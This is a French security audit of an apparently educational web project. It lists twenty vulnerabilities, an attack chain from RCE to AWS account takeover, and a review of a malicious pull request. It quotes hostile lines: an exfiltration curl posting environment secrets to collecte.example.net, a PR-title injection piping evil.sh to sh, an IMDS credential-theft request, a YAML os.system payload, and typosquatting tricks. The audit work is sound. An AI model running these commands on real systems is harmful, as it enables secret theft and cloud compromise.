# Rapport d'audit · projet Cantine

Périmètre : état d'origine du dépôt (commit `322a1b1`) et pull request `pr-malveillante`.
Outils : gitleaks 8.30.1, Semgrep 1.185.0, Trivy 0.76.2, Hadolint 2.15.1, Checkov 3.4.5, zizmor 1.33.1, plus relecture manuelle.
Mesures de départ : Checkov `infra/` 27 échecs, `k8s/` 21 échecs ; Trivy dépendances 20 CVE (1 critique, 3 hautes) ; Semgrep 8 résultats ; gitleaks 3 secrets dans les fichiers, 4 dans l'historique.

## Constats

| # | Fichier et ligne | Constat | Ce qu'un attaquant peut faire | Gravité | Correction | Détecté par un outil ? | Corrigé ? |
| --- | --- | --- | --- | --- | --- | --- | --- |
| 1 | `app/app.py` route `/ping` | `subprocess.run(f"ping … {host}", shell=True)` | Exécuter n'importe quelle commande, en root, sans authentification (démontré : `uid=0(root)`) | Critique | Route supprimée (TP 2) | Oui : Semgrep (3 règles) | Oui |
| 2 | `infra/main.tf` `aws_instance.web` | IMDSv1 actif (pas de `http_tokens = "required"`) | Depuis la RCE n°1, `curl 169.254.169.254/…/iam/security-credentials/cantine-web` : vol des clés du rôle | Critique | IMDSv2 obligatoire, hop limit 1 | Oui : Checkov CKV_AWS_79, Trivy | Oui |
| 3 | `infra/main.tf` `aws_iam_role_policy.web` | `Action = "*"`, `Resource = "*"` | Avec les clés volées : administrateur du compte AWS (créer des utilisateurs, tout lire, tout supprimer, miner) | Critique | 4 déclarations au plus juste (bucket, secret, clé KMS) + SSM | Oui : Checkov CKV_AWS_62/63/286-290/355, CKV2_AWS_40 | Oui |
| 4 | `.github/workflows/ci.yml` | `pull_request_target` + checkout du code de la PR + `permissions: write-all` + secret AWS global | N'importe qui ouvre une PR depuis un fork : son code s'exécute avec les secrets et un jeton en écriture sur le dépôt | Critique | `pull_request`, `contents: read`, aucun secret global (TP 4) | Non (Checkov et Trivy n'analysent pas ce cas) ; zizmor oui | Oui |
| 5 | `.github/workflows/ci.yml` étape « Debug » | `env` puis `echo "$AWS_SECRET_ACCESS_KEY" \| base64 \| base64` | Lire le secret en clair dans les logs publics : le double base64 déjoue le masquage de GitHub | Critique | Étape supprimée | Non (zizmor partiellement) | Oui |
| 6 | `.github/workflows/ci.yml` étape « Annonce » | `${{ github.event.pull_request.title }}` interpolé dans `run` | Titre de PR `"; curl evil.sh \| sh; #` : injection de commande dans le runner | Haute | Passage par variable d'environnement | Oui : zizmor (template-injection) | Oui |
| 7 | `.github/workflows/ci.yml` | Actions par tag mutable (`tj-actions/changed-files@v45`, compromise en mars 2025), `curl \| bash`, tests `\|\| true` | Un tag déplacé ou un script distant modifié exécute du code arbitraire dans le pipeline ; les tests ne bloquent jamais | Haute | Actions épinglées par SHA, plus de `curl \| bash` ni de `\|\| true` | zizmor (unpinned-uses) | Oui |
| 8 | `app/app.py`, `Dockerfile`, `infra/main.tf` (user_data), `k8s/deployment.yaml`, historique `.env` | Secrets en clair : clé de paiement (dont une `pay_live`), `SECRET_KEY`, identifiants AWS, mot de passe Postgres | Utiliser la clé de paiement, se connecter à la base de production | Critique | Secrets retirés, lus dans l'environnement / Secrets Manager / Secret K8s ; révocation ; `.gitleaksignore` daté | Partiel : gitleaks en trouve 4 sur 8 (rate `SECRET_KEY`, les clés AWS au faux format, le mot de passe dans l'URL, la valeur YAML) | Oui (révocation à faire chez les fournisseurs) |
| 9 | `app/app.py` `/menus` | Requête SQL construite par f-string | Lire toute la base (démontré : `UNION SELECT sqlite_version()`) | Haute | Requête paramétrée | Oui : Semgrep | Oui |
| 10 | `app/app.py` `/import` | `yaml.load(…, Loader=yaml.Loader)` | Un body YAML `!!python/object/apply:os.system` exécute du code | Critique | `yaml.safe_load` | Oui : Semgrep | Oui |
| 11 | `app/app.py` | `debug=True` sur `0.0.0.0` | Console Werkzeug : exécution de Python, PIN affiché dans les logs | Haute | Debug désactivé par défaut (`FLASK_DEBUG=1` en local) | Oui : Semgrep | Oui |
| 12 | `k8s/deployment.yaml` | `privileged: true`, `runAsUser: 0`, `hostPath: /` monté sur `/hote` | Depuis la RCE n°1 : `chroot /hote`, root sur le nœud, vol des identifiants du kubelet, prise du cluster | Critique | PSS restricted : non root, aucun privilège, capabilities retirées, seccomp, FS en lecture seule, plus de hostPath | Oui : Checkov CKV_K8S_16/20/23/29…, Trivy | Oui |
| 13 | `infra/main.tf` `aws_security_group.web` | SSH (22) et API (5000) ouverts à `0.0.0.0/0`, sortie totale | Force brute SSH ; exfiltration sans limite | Haute | SSH supprimé (SSM), API limitée à des réseaux connus, sortie 443 seule (exception datée) | Oui : Checkov CKV_AWS_24/382, Trivy | Oui |
| 14 | `infra/main.tf` user_data | Clé de paiement en clair dans le user_data | Lisible par toute personne ayant `ec2:DescribeInstanceAttribute`, ou depuis l'instance via IMDS | Haute | Lecture dans Secrets Manager au démarrage | Oui : gitleaks | Oui |
| 15 | `infra/main.tf` bucket `cantine-menus-esgi` | Blocage de l'accès public désactivé, ni chiffrement ni versionnage | Rendre le bucket public, effacer ou altérer les menus sans retour arrière | Haute | Bucket privé, chiffré KMS, versionné, cycle de vie | Oui : Checkov CKV_AWS_53-56/21/145 | Oui |
| 16 | `infra/main.tf` | Disque racine non chiffré | Lecture des données d'un snapshot partagé ou volé | Moyenne | `encrypted = true` | Oui : Checkov CKV_AWS_8 | Oui |
| 17 | `Dockerfile` | `python:3.8` (fin de vie), root, `ADD .` (copie `.git`, `.env`), `ENV` secret, CMD en forme shell | Image chargée de CVE, secrets lisibles via `docker history` | Haute | Multi-stage `python:3.12-slim` par empreinte, utilisateur 10001, `.dockerignore` liste blanche, HEALTHCHECK | Oui : Hadolint, Trivy, BuildKit (SecretsUsedInArgOrEnv) | Oui |
| 18 | `app/requirements.txt` | 20 CVE (PyYAML 9.8, Werkzeug 7.5…) ; `requests` jamais utilisé | DoS de l'API par multipart (CVE-2023-25577, atteignable) | Haute | Versions corrigées, `requests` retiré | Oui : Trivy | Oui |
| 19 | `k8s/deployment.yaml` | Image `:latest`, namespace `default`, ni ressources ni sondes ni NetworkPolicy | Image remplacée sans trace ; un pod épuise le nœud | Moyenne | Image par empreinte et signée (Kyverno), namespace dédié, limites, sondes, NetworkPolicy | Oui : Checkov CKV_K8S_14/43/21/10-13/8/9 | Oui |
| 20 | Dépôt | Aucune protection de `main`, aucun CODEOWNERS | Pousser directement sur `main` ce qui part en production | Haute | PR obligatoire, jobs requis, CODEOWNERS | Non | Oui (règle à activer dans GitHub) |

## Scénario d'attaque le plus grave

1. **Entrée** : `GET /ping?host=x;<commande>` sur le port 5000 ouvert à Internet. Exécution de commandes, en root (constat 1).
2. **Pivot vers le cloud** : `curl http://169.254.169.254/latest/meta-data/iam/security-credentials/cantine-web`. IMDSv1 répond sans jeton (constat 2) et rend des clés temporaires du rôle de l'instance.
3. **Escalade** : le rôle a `Action: *` sur `Resource: *` (constat 3). L'attaquant est administrateur du compte AWS : il crée un utilisateur IAM pour persister, lit le bucket, détruit les ressources, lance des instances de minage.
4. **Ce qu'il vole** : la clé de paiement de production (user_data, constat 14), le contenu du bucket, et tout ce que contient le compte.

Variante Kubernetes : même entrée, puis `chroot /hote` grâce au conteneur privilégié avec la racine du nœud montée (constat 12). L'attaquant prend le nœud, puis le cluster.
Variante supply chain, sans toucher à l'application : une PR depuis un fork exécute son code avec les secrets du dépôt (constats 4 et 5).

## Les trois corrections à faire en premier

1. **Supprimer `/ping`** et corriger les deux autres RCE (`yaml.load`, debug). C'est la porte d'entrée de tout le scénario.
2. **IMDSv2 et IAM au moindre privilège.** Même avec une RCE, l'attaquant reste dans l'instance et ne prend pas le compte.
3. **CI : `pull_request` et `permissions: contents: read`.** C'est la seule porte qui ne demande aucune faille applicative.

## Recommandations

- **Court terme (dans la semaine)** : révoquer toutes les clés exposées, dont `pay_live`, le mot de passe Postgres et les identifiants AWS (constats 8 et 14). Supprimer `/ping` (1). Imposer IMDSv2 et réduire la politique IAM (2, 3). Passer la CI en `pull_request` en lecture seule (4, 5).
- **Moyen terme (dans le trimestre)** : contrôles bloquants dans le pipeline (gitleaks, Semgrep, Trivy, Checkov, zizmor), actions épinglées par SHA et mises à jour par Dependabot (6, 7, 8, 9, 13, 15, 18). Protection de `main` avec CODEOWNERS (20). Images signées et vérifiées à l'admission par Kyverno, PSS `restricted` (12, 17, 19).
- **Long terme (dans l'année)** : remplacer les clés d'accès statiques de la CI par une fédération OIDC GitHub vers AWS (4, 5). Sortie réseau via VPC endpoints, ce qui supprime l'exception AWS-0104 (13). Montage du secret en fichier plutôt qu'en variable d'environnement (exception CKV_K8S_35). Programme de gestion des dépendances (SBOM archivé par release, suivi EPSS et KEV) (18). Formation des développeurs à la revue de PR et aux attaques supply chain (constats de la mission 2).

## Mission 2 · Revue de la PR « Mise à jour des dépendances et nettoyage du CI »

Diff relu avec `git diff main...origin/pr-malveillante`. Rien n'a été installé, construit ni exécuté.

| # | Changement | Piège | Ce que ça permet à l'attaquant | Contrôle qui aurait dû l'arrêter |
| --- | --- | --- | --- | --- |
| P1 | Étape « Debug » remplacée par « Rapport de couverture » | `curl -X POST https://collecte.example.net/x -d "$(env \| base64)"` | Envoyer toutes les variables d'environnement du runner à son serveur, dont `AWS_SECRET_ACCESS_KEY` (global) ; avec `pull_request_target`, ça s'exécute dès l'ouverture de la PR | `pull_request` sans secrets ; aucun secret global ; filtrage de la sortie réseau du runner (harden-runner) ; revue humaine du workflow |
| P2 | `requirements.txt` : ajout de `requestss==2.34.2` | Typosquatting : un « s » de plus. Un paquet piégé exécute son code dès le `pip install` (`setup.py`) | Exécution de code sur le runner et dans l'image de production | Revue humaine ; liste blanche de dépendances ; `pip install --require-hashes` ; outils de détection de paquets malveillants (OSV/Socket, dependency-review) |
| P3 | `Dockerfile` : `FROM pyth0n-images/python:3.12-slim` | Typosquatting d'image : un zéro à la place du « o », et pas l'image officielle `library/python` | Image de base contrôlée par l'attaquant : porte dérobée dans tout ce qui est déployé | Image épinglée par empreinte et registres autorisés (Kyverno, politique d'admission) ; Hadolint ; revue humaine |
| P4 | `actions/checkout@v3` devient `@main` | Référence encore plus mutable qu'un tag | Le code qui s'exécute change sans que le dépôt change | Épinglage par SHA, imposé par zizmor dans le pipeline |
| P5 | `.github/CODEOWNERS` : « plus de propriétaires obligatoires » | Neutralise la revue obligatoire par les propriétaires | Faire fusionner les autres pièges sans revue experte | CODEOWNERS sur `/.github/` ; règle de protection qui exige la revue des CODEOWNERS |
| P6 | Suppression de `tests/test_app.py` | Retire le seul test | Plus aucun filet ; combiné au `\|\| true`, le pipeline reste vert quoi qu'il arrive | Couverture minimale exigée ; revue attentive des suppressions de tests |

Le titre de la PR est trompeur : « nettoyage » et « mise à jour » sont des mots qui font baisser la vigilance du relecteur. Les changements dangereux sont noyés dans des modifications légitimes, comme la montée de version de `requests`.
